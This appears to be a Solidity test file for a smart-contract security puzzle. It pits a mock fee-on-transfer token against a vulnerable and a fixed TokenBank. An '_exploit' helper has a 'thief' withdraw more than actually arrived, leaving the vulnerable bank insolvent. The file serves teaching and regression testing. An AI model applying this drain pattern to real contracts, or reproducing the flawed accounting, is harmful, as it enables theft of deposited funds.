// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {TokenBank} from "../src/TokenBank.sol";
import {TokenBankFixed} from "../src/TokenBankFixed.sol";
interface Vm { function prank(address) external; function deal(address, uint256) external; function warp(uint256) external; }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
import {IERC20} from "../src/TokenBank.sol";
import {IERC20 as IERC20F} from "../src/TokenBankFixed.sol";
contract Tok {
    mapping(address => uint256) public balanceOf; mapping(address => mapping(address => uint256)) public allowance; uint256 public feeBps;
    constructor(uint256 f) { feeBps = f; }
    function mint(address to, uint256 a) external { balanceOf[to] += a; }
    function approve(address s, uint256 a) external returns (bool) { allowance[msg.sender][s] = a; return true; }
    function _move(address f, address t, uint256 a) internal { balanceOf[f] -= a; balanceOf[t] += a - a * feeBps / 10_000; }
    function transfer(address t, uint256 a) external returns (bool) { _move(msg.sender, t, a); return true; }
    function transferFrom(address f, address t, uint256 a) external returns (bool) { allowance[f][msg.sender] -= a; _move(f, t, a); return true; }
}
interface IB { function deposit(uint256) external; function withdraw(uint256) external; function balanceOf(address) external view returns (uint256); }
contract Puzzle025Test {
    address alice = address(0xA11CE); address thief = address(0xBAD);
    function _deploy(bool f, uint256 fee) internal returns (IB b, Tok t) { t = new Tok(fee); b = f ? IB(address(new TokenBankFixed(IERC20F(address(t))))) : IB(address(new TokenBank(IERC20(address(t))))); }
    function _dep(IB b, Tok t, address w, uint256 a) internal { t.mint(w, a); vm.prank(w); t.approve(address(b), a); vm.prank(w); b.deposit(a); }
    function _exploit(IB b, Tok t) internal { _dep(b, t, alice, 1000); _dep(b, t, thief, 1000); vm.prank(thief); b.withdraw(1000); }
    function test_exploitWorksOnVulnerable() public { (IB b, Tok t) = _deploy(false, 100); _exploit(b, t); require(b.balanceOf(alice) == 1000 && t.balanceOf(address(b)) < 1000, "bank owes more than it holds"); }
    function test_exploitFailsOnFixed() public { (IB b, Tok t) = _deploy(true, 100); _dep(b, t, alice, 1000); _dep(b, t, thief, 1000); require(b.balanceOf(thief) == 990, "credited what arrived"); vm.prank(thief); b.withdraw(990); require(t.balanceOf(address(b)) == b.balanceOf(alice), "solvent"); vm.prank(alice); b.withdraw(990); }
    function _normal(IB b, Tok t) internal { _dep(b, t, alice, 500); vm.prank(alice); b.withdraw(500); require(t.balanceOf(alice) == 500, "round trip"); }
    function test_normalUseVulnerable() public { (IB b, Tok t) = _deploy(false, 0); _normal(b, t); }
    function test_normalUseFixed() public { (IB b, Tok t) = _deploy(true, 0); _normal(b, t); }
}
